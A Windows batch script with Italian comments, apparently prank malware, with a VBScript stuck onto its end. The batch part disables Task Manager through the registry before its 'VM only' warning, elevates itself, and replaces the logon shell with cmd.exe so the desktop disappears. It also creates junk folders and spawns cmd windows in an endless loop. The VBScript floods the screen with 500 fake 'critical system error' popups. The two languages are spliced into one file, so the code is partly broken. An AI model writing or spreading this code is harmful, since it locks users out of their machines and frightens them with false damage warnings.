@echo off
REG ADD "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v "DisableTaskMgr" /t REG_DWORD /d "1" /f
echo Gestione attivita' disabilitata.
color 0c
title Esperimento Blocco Totale VM

REM Esegui questo script come amministratore
if not "%~1"=="admin" (
    powershell -Command "Start-Process -FilePath '%~f0' -Verb RunAs -ArgumentList 'admin'"
    exit /b
)

echo.
echo ========================================================
echo   ATTENZIONE ESPERIMENTO: Questo script disabilita l'interfaccia grafica di Windows.
echo   Avrai solo uno sfondo nero e il CMD/Task Manager.
echo   Esegui solo in una VM isolata.
echo ========================================================
echo.
pause

echo Disabilitazione di explorer.exe all'avvio in corso...

REM Imposta la shell di sistema su CMD invece di explorer.exe
reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "cmd.exe" /f

echo.
echo Blocco quasi totale attivato.
echo Devi riavviare la VM ora per vedere l'effetto.
echo Dopo il riavvio, si aprira' solo un prompt dei comandi.
echo.
title Creazione Cartelle Patata

REM Ottieni il percorso del desktop dell'utente corrente
REM %USERPROFILE% e' il percorso della directory dell'utente
set DESKTOP_PATH=%USERPROFILE%\Desktop

echo Creazione di 10 cartelle sul desktop in corso...

REM Ciclo FOR per creare le cartelle da 1 a 10
for /L %%i in (1,1,10) do (
    mkdir "%DESKTOP_PATH%\Patata%%i"
    echo Creata cartella: Patata%%i
)

echo.
echo Operazione completata. Controlla il tuo desktop.
title SPAMMER CMD - Sperimentale

echo STARTING INFINITE LOOP - PREMI CTRL+C PER FERMARE

:LOOP
REM Avvia una nuova istanza di CMD in un ciclo infinito
start cmd /k echo Questa e' una finestra spam.
goto LOOP
Dim objShell, i
Set objShell = WScript.CreateObject("WScript.Shell")

' Imposta un titolo per le finestre di errore
WindowTitle = "Errore Critico del Sistema Operativo"

' Avvia un ciclo per creare molte finestre di messaggio
For i = 1 To 500
    ' Mostra un pop-up con il simbolo di errore critico (vbCritical = 16)
    objShell.Popup "Si e' verificato un errore critico. File di sistema danneggiati. Arresto imminente.", 1, WindowTitle, vbCritical
    
    ' Rallenta leggermente per non bloccare la VM istantaneamente, ma rimanere veloce
    WScript.Sleep 50
Next

' Un messaggio finale prima di chiudere lo script
objShell.Popup "Sessione terminata a causa di errori multipli.", 5, "Sistema Distrutto", vbCritical




